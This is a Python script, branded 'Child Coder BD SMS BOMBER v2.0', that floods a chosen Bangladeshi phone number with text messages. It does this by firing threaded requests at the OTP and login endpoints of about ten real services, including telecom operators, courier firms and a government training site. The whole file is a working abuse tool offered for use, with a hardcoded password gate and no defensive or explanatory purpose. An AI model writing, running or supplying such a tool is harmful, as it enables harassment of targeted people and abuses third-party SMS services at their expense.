import os
import time
import threading
import requests

PASSWORD = "ccb007"

def banner():
    os.system("clear")
    print(r"""\033[1;32m
_________ .__    .__.__       .___ _________            .___             __________ 
\_   ___ \|  |__ |__|  |    __| _/ \_   ___ \  ____   __| _/___________  \______   \
/    \  \/|  |  \|  |  |   / __ |  /    \  \/ /  _ \ / __ |/ __ \_  __ \  |    |  _/
\     \___|   Y  \  |  |__/ /_/ |  \     \___(  <_> ) /_/ \  ___/|  | \/  |    |   \
 \______  /___|  /__|____/\____ |   \______  /\____/\____ |\___  >__|     |______  /
        \/     \/              \/          \/            \/    \/                \/ 
    .___                                                                            
  __| _/                                                                            
 / __ |                                                                             
/ /_/ |                                                                             
\____ |                                                                             
     \/                                                                             

  Child Coder BD SMS BOMBER v2.0
\033[0m""")

def password_prompt():
    print("\033[1;31m[!] This tool is password protected.\033[0m")
    pw = input("Enter password: ")
    if pw != PASSWORD:
        print("\033[1;31m[-] Incorrect Password. Exiting...\033[0m")
        exit()
    print("\033[1;32m[+] Access Granted!\033[0m")
    time.sleep(1)

def menu():
    banner()
    print("\n\033[1;36m[1] Start SMS Bombing\n[2] Exit\033[0m")
    choice = input("Select an option: ")
    if choice == "1":
        start_bombing()
    else:
        print("\033[1;31m[-] Exiting...\033[0m")
        exit()

def get_target():
    number = input("Enter target number (01XXXXXXXXX): ")
    if number.startswith("01") and len(number) == 11:
        return number, "880" + number[1:]
    else:
        print("Invalid number format.")
        return get_target()

def get_amount():
    try:
        amount = int(input("Enter amount of SMS to send (10-100): "))
        if amount < 10:
            print("Minimum amount is 10. Using 10")
            return 10
        elif amount > 100:
            print("Maximum amount is 100. Using 100")
            return 100
        else:
            return amount
    except:
        print("Invalid amount. Using default 50")
        return 50

counter = 0
lock = threading.Lock()
stop_bombing = False

def update_counter():
    global counter
    with lock:
        counter += 1
        print(f"\033[1;32m[+] SMS Sent: {counter}\033[0m")

def fast_apis(phone, full):
    global stop_bombing
    if stop_bombing:
        return
        
    try:
        requests.get(f"https://mygp.grameenphone.com/mygpapi/v2/otp-login?msisdn={full}&lang=en&ng=0", timeout=5)
        update_counter()
    except: pass

    if stop_bombing:
        return
        
    try:
        requests.get(f"https://fundesh.com.bd/api/auth/generateOTP?service_key=&phone={phone}", timeout=5)
        update_counter()
    except: pass

def normal_apis(phone, full):
    global stop_bombing
    apis = [
        ("https://webloginda.grameenphone.com/backend/api/v1/otp", {"msisdn": full}),
        ("https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", {"phone": phone}),
        ("https://api.osudpotro.com/api/v1/users/send_otp", {"phone": phone}),
        ("https://api.apex4u.com/api/auth/login", {"phone": phone}),
        ("https://bb-api.bohubrihi.com/public/activity/otp", {"phone": phone}),
        ("https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp", {"mobile": phone}),
        ("https://training.gov.bd/backoffice/api/user/sendOtp", {"phone": phone}),
        ("https://da-api.robi.com.bd/da-nll/otp/send", {"msisdn": full}),
    ]

    for url, data in apis:
        if stop_bombing:
            break
        try:
            requests.post(url, json=data, timeout=5)
            update_counter()
        except: pass

def start_bombing():
    global counter, stop_bombing
    
    phone, full = get_target()
    amount = get_amount()
    
    counter = 0
    stop_bombing = False
    
    print(f"\n\033[1;33m[!] Starting SMS bombing to {phone}")
    print(f"[!] Target amount: {amount} SMS")
    print("[!] Press Ctrl+C to stop early\n\033[0m")
    
    try:
        sent_count = 0
        while sent_count < amount and not stop_bombing:
            threads = []

            for _ in range(3):
                if sent_count >= amount or stop_bombing:
                    break
                t = threading.Thread(target=fast_apis, args=(phone, full))
                t.start()
                threads.append(t)

            if sent_count < amount and not stop_bombing:
                t = threading.Thread(target=normal_apis, args=(phone, full))
                t.start()
                threads.append(t)

            for t in threads:
                t.join()
                
            sent_count = counter
            time.sleep(1)
            
    except KeyboardInterrupt:
        stop_bombing = True
        print("\n\033[1;31m[!] Stopping SMS bombing...\033[0m")
    
    print(f"\n\033[1;32m[+] Finished! Total SMS sent: {counter}\033[0m")
    input("\nPress Enter to continue...")
    menu()

if __name__ == "__main__":
    banner()
    password_prompt()
    menu()
